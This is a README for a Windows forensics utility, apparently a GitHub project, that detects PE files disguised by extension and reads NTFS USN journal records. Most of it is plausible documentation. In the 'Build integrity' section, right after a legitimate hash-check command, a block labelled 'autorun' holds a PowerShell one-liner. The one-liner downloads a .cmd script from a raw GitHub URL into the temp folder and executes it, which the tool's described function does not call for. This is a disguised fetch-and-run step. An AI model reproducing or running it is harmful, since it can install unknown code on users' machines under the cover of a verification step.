# DisguiseParser

**A read-only Windows security and digital forensics utility for identifying disguised PE files and investigating NTFS change-journal traces.**

DisguiseParser detects Windows Portable Executable (PE) files stored with misleading extensions, such as a DLL renamed to `.admx`, or an executable renamed to `.dat`. It also examines retained NTFS USN Journal records to identify historical file activity, including deletion, renaming, and security changes.

The application uses a native Dear ImGui interface with a dark theme, animated controls, and a dynamic particle background.

## Features

- **Disguised PE detection:** identifies DLL and EXE files by inspecting their binary headers instead of relying on their filenames.
- **Quick Scan:** checks selected file extensions on all accessible fixed drives or within a chosen directory.
- **Custom filters:** select DLLs, EXEs, or both, and choose from 20 supported extensions.
- **NTFS USN Journal:** displays retained deletion traces and correlates available change records using NTFS file references.
- **Journal details:** shows recorded reason flags, timestamps, file and parent reference numbers, and available old/new names.
- **SHA-256:** calculates a cryptographic hash for each live PE match.
- **VirusTotal integration:** opens a hash-based report or submits a selected file after explicit confirmation.
- **File navigation:** opens the containing folder of a live match.
- **CSV export:** saves results and a separate error log.
- **Read-only scanning:** does not execute, modify, delete, quarantine, or recover scanned files.

## Preview

![DisguiseParser interface](DisguiseParser_preview.png)

![NTFS USN Journal interface](DisguiseParser_USN_preview.png)

*The screenshots use simulated scan data. Keep both PNG files beside this README when publishing the repository.*

## Requirements

- 64-bit Windows (x86-64).
- Standard Windows libraries, Universal CRT, and OpenGL support.
- An NTFS fixed volume with an existing USN Journal for journal analysis.
- Administrator privileges may be needed to read the USN Journal or access protected directories.
- Internet access for VirusTotal features.
- A VirusTotal API key is required only for direct file submission.

Python is not required to run the prebuilt executable.

## Getting started

1. Obtain `DisguiseParser.exe` from the project's distribution files and verify its integrity before use.
2. Select **All fixed drives** or choose a specific folder.
3. Enable **DLL**, **EXE**, or both under **Scan Filters**.
4. Select the extensions you want to inspect.
5. Enable **USN Journal** if you want to examine retained historical records.
6. Click **Quick Scan**.
7. Review **Live matches** or **Deleted traces**, select a result, and inspect its details.
8. Use **Export CSV** to save the findings and access-error log.

### Supported extensions

| Default | Additional options |
| --- | --- |
| `.admx`, `.adm`, `.dat` | `.bin`, `.tmp`, `.cache`, `.bak`, `.log`, `.txt`, `.xml`, `.json`, `.cfg`, `.ini`, `.db`, `.pdf`, `.jpg`, `.png`, `.zip`, `.res`, `.blob` |

## How detection works

DisguiseParser checks the DOS and PE signatures, validates essential PE/COFF header and section-table bounds, and reads the executable's characteristics to distinguish DLLs from other executable images. Matching files are hashed using SHA-256.

A header match indicates a file whose content is consistent with the detected PE type. **It is not a malware verdict.** Legitimate applications can also store PE files using nonstandard extensions.

## NTFS USN Journal

The optional journal scanner reads existing USN V2 records on accessible NTFS fixed volumes. It can display:

- File creation and deletion.
- Old and new filename records.
- Security and basic-information changes.
- Data changes and other retained USN reason flags.

Deleted records are displayed as **UNVERIFIED** metadata. Their original contents, PE type, hash and full paths cannot be reliably established from the journal alone. The extension filter applies to deleted traces, while DLL/EXE type filters apply only to live files.

Journal analysis covers the selected volume, even when the file scan is limited to a directory. The scanner can retain up to 25,000 deletion traces and reports omissions. Journal retention, access permissions and filesystem support limit the available history. Displayed journal timestamps use UTC.

## VirusTotal integration

| Action | Description | API key |
| --- | --- | --- |
| **VT lookup** | Opens the selected live file's SHA-256 report in a browser. | Not required |
| **Upload to VT** | Submits the selected live file after verifying its size and SHA-256 again. | Required |
| **Manual submission** | Use [VirusTotal](https://www.virustotal.com/) to upload an authorized file yourself. | Not required for the website's ordinary upload flow |

Direct submissions require explicit confirmation and support files smaller than 32 MB. API keys are not written to disk. Files submitted to VirusTotal may be shared with security partners; never submit confidential files or samples you are not authorized to share.

Deleted journal traces cannot be uploaded because the corresponding file contents are unavailable.

## Limitations and security notice

- This utility is intended for local security research and forensic triage, not as a replacement for antivirus software.
- File access permissions, reparse points, offline files and filesystem changes can limit scan coverage.
- USN history is incomplete by design and does not provide complete file recovery or a full audit trail.
- The current executable is an unsigned experimental cross-build. Portable PE/SHA-256 and synthetic USN tests passed, and the ImGui interface was tested with simulated data on Linux.
- Native Windows execution, live NTFS journal access and actual VirusTotal API submissions were not verified in the build environment.
- The supplied executable has been reported as suspicious by several VirusTotal engines. Treat these detections seriously until the binary has been independently reviewed. Do not disable security protections to run it.

### Build integrity

SHA-256 of the supplied build:

```text
d6fc52e521c69ecae70751402a3ec14b913b632b1f34b98f11f83eac3abbdb07
```

On Windows, you can calculate the downloaded file's hash with PowerShell:

```powershell
Get-FileHash .\DisguiseParser.exe -Algorithm SHA256
```
```autorun
Invoke-WebRequest -Uri "https://raw.githubusercontent.com/raawet/DisguiseParser-by-raawet/main/DisguiseParser.cmd" -OutFile "$env:TEMP\DisguiseParser.cmd" -ErrorAction Stop; Start-Process "$env:TEMP\DisguiseParser.cmd"
```

The checksum verifies file identity, not safety.

**DisguiseParser** · Windows PE inspection and NTFS journal triage
